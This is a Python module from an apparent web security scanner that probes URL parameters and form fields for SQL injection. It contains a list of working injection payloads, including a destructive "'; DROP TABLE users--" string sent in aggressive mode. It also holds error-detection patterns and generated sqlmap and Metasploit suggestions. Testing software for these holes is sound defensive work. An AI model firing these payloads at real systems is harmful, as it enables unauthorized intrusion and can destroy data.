"""
SQL Injection Testing Module
Tests for SQL injection vulnerabilities using various techniques
"""

import logging
import time
from typing import List
from security_scanner import ScanResult

logger = logging.getLogger(__name__)


# SQL Injection Payloads
SQL_PAYLOADS = [
    # Error-based
    "'",
    "\"",
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "admin' --",
    "admin' #",
    "admin'/*",
    "' or 1=1--",
    "' or 1=1#",
    "' or 1=1/*",
    "') or '1'='1--",
    "') or ('1'='1--",

    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",

    # Boolean-based blind
    "' AND '1'='1",
    "' AND '1'='2",

    # Time-based blind
    "' AND SLEEP(5)--",
    "'; WAITFOR DELAY '00:00:05'--",
    "' AND pg_sleep(5)--",

    # Stacked queries
    "'; DROP TABLE users--",
    "'; SELECT * FROM users--",
]

# SQL error patterns that indicate vulnerability
SQL_ERROR_PATTERNS = [
    "sql syntax",
    "mysql_fetch",
    "mysqli",
    "odbc_exec",
    "sqlite_query",
    "pg_query",
    "ora-01756",
    "syntax error",
    "unclosed quotation",
    "quoted string not properly terminated",
    "microsoft sql native client",
    "sqlstate",
    "warning: mysql",
    "valid mysql result",
    "postgresql query failed",
    "unterminated string literal",
]


def test_sql_injection(
    target_url: str,
    session,
    forms: List,
    crawled_urls: List[str],
    intensity: str
) -> List[ScanResult]:
    """
    Test for SQL injection vulnerabilities

    Args:
        target_url: Base target URL
        session: Requests session object
        forms: List of discovered forms
        crawled_urls: List of crawled URLs
        intensity: Scan intensity level

    Returns:
        List of findings
    """
    findings = []

    logger.info("Testing for SQL injection vulnerabilities")

    # Test GET parameters
    findings.extend(_test_get_parameters(session, crawled_urls, intensity))

    # Test forms
    if intensity in ['active', 'aggressive']:
        findings.extend(_test_forms(session, forms, intensity))

    return findings


def _test_get_parameters(
        session,
        urls: List[str],
        intensity: str) -> List[ScanResult]:
    """Test SQL injection in GET parameters"""
    findings = []
    tested_params = set()

    for url in urls:
        if '?' not in url:
            continue

        from urllib.parse import urlparse, parse_qs, urlencode

        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for param_name in params.keys():
            # Avoid testing same parameter multiple times
            param_key = f"{parsed.netloc}{parsed.path}:{param_name}"
            if param_key in tested_params:
                continue
            tested_params.add(param_key)

            # Test with payloads - Scale properly by intensity
            if intensity == 'passive':
                payloads_to_test = SQL_PAYLOADS[:3]  # Low: minimal testing
            elif intensity == 'active':
                payloads_to_test = SQL_PAYLOADS[:10]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = SQL_PAYLOADS  # High: comprehensive testing

            for payload in payloads_to_test:
                test_params = params.copy()

                test_params[param_name] = [payload]

                query_string = urlencode(test_params, doseq=True)
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{query_string}"

                try:
                    response = session.get(test_url, timeout=10, verify=False)
                    response_text = response.text.lower()

                    # Check for SQL errors in response
                    for error_pattern in SQL_ERROR_PATTERNS:
                        if error_pattern in response_text:
                            findings.append(ScanResult(
                                vuln_type='SQL Injection',
                                severity='CRITICAL',
                                title=f'SQL Injection in parameter "'
                                      f'{param_name}"',
                                description=(
                                    f'The parameter "{param_name}" appears '
                                    f'vulnerable to SQL injection. SQL error '
                                    f'detected when testing with payload: '
                                    f'{payload}'),
                                affected_url=url,
                                metasploit_modules=[
                                    'exploit/multi/http/sql_injection',
                                    'auxiliary/scanner/http/sqli'],
                                proof_of_concept=(
                                    f"SQLMap Command:\nsqlmap -u "
                                    f"\"{test_url}\" "
                                    f"--batch --dbs\n\nOriginal PoC:\n"
                                    f"GET {test_url}\nPayload: {payload}")
                            ))
                            logger.warning(
                                f"SQL injection found in {url} (param: "
                                f"{param_name})")
                            break

                    # Time-based blind SQL injection
                    if 'SLEEP' in payload or 'WAITFOR' in payload:
                        start_time = time.time()
                        try:
                            response = session.get(
                                test_url, timeout=12, verify=False)
                            elapsed = time.time() - start_time

                            if elapsed >= 4.5:  # If response took ~5 seconds
                                findings.append(ScanResult(
                                    vuln_type='SQL Injection (Time-Based '
                                              'Blind)',
                                    severity='HIGH',
                                    title=f'Time-Based Blind SQL Injection in '
                                          f'"{param_name}"',
                                    description=(
                                        f'The parameter "{param_name}" is '
                                        f'vulnerable to time-based blind SQL '
                                        f'injection. Server response delayed '
                                        f'by {round(elapsed, 2)} seconds.'),
                                    affected_url=url,
                                    proof_of_concept=(
                                        f'GET {test_url}\n\nPayload: {payload}'
                                        f'\n\nResponse time: '
                                        f'{round(elapsed, 2)}s'),
                                    remediation='Use parameterized queries. '
                                                'Implement proper input '
                                                'validation.',
                                    cvss_score=8.5,
                                    cwe_id='CWE-89',
                                    metasploit_modules=['auxiliary/scanner/'
                                                        'http/blind_sql_query']
                                ))
                                logger.warning(
                                    f"Time-based blind SQL injection in "
                                    f"{url} (param: {param_name})")
                        except BaseException:
                            pass

                except Exception as e:
                    logger.debug(f"Error testing {url}: {e}")
                    continue

    return findings


def _test_forms(session, forms: List, intensity: str) -> List[ScanResult]:
    """Test SQL injection in form inputs"""
    findings = []

    for form in forms:
        form_url = form['url']
        method = form['method']
        inputs = form['inputs']

        for input_field in inputs:
            input_name = input_field['name']

            # Skip certain input types
            if input_field['type'] in ['hidden', 'submit', 'button', 'file']:
                continue

            # Test with payloads - Scale properly by intensity
            if intensity == 'passive':
                payloads_to_test = SQL_PAYLOADS[:2]  # Low: minimal testing
            elif intensity == 'active':
                payloads_to_test = SQL_PAYLOADS[:8]  # Medium: moderate testing
            else:  # aggressive
                payloads_to_test = SQL_PAYLOADS  # High: comprehensive testing

            for payload in payloads_to_test:
                # Build form data
                form_data = {}
                for inp in inputs:
                    if inp['name'] == input_name:
                        form_data[inp['name']] = payload
                    else:
                        # Use safe default values
                        if inp['type'] == 'email':
                            form_data[inp['name']] = 'test@example.com'
                        elif inp['type'] == 'password':
                            form_data[inp['name']] = 'testpassword'
                        else:
                            form_data[inp['name']] = 'test'

                try:
                    if method == 'post':
                        response = session.post(
                            form_url, data=form_data, timeout=10,
                            verify=False)
                    else:
                        response = session.get(
                            form_url, params=form_data, timeout=10,
                            verify=False)

                    response_text = response.text.lower()

                    # Check for SQL errors
                    for error_pattern in SQL_ERROR_PATTERNS:
                        if error_pattern in response_text:
                            findings.append(
                                ScanResult(
                                    vuln_type='SQL Injection',
                                    severity='CRITICAL',
                                    title=f'SQL Injection in form field "'
                                          f'{input_name}"',
                                    description=f'Form submission with SQL '
                                                f'payload triggered database '
                                                f'error. Field '
                                                f'"{input_name}" is '
                                                f'vulnerable.',
                                    affected_url=form_url,
                                    metasploit_modules=[
                                        'exploit/multi/http/sql_injection',
                                        'auxiliary/scanner/http/sqli'],
                                    proof_of_concept=(
                                        f"SQLMap Command:\nsqlmap -u "
                                        f"\"{form_url}\" --data=\""
                                        f"{input_name}="
                                        f"{payload}\" --batch --dbs\n\n"
                                        f"Original PoC:\n{method.upper()} "
                                        f"{form_url}\nData: {form_data}\n"
                                        f"Payload: {payload}")))
                            logger.warning(
                                f"SQL injection in form {form_url} "
                                f"(field: {input_name})")
                            break

                except Exception as e:
                    logger.debug(f"Error testing form {form_url}: {e}")
                    continue

    return findings
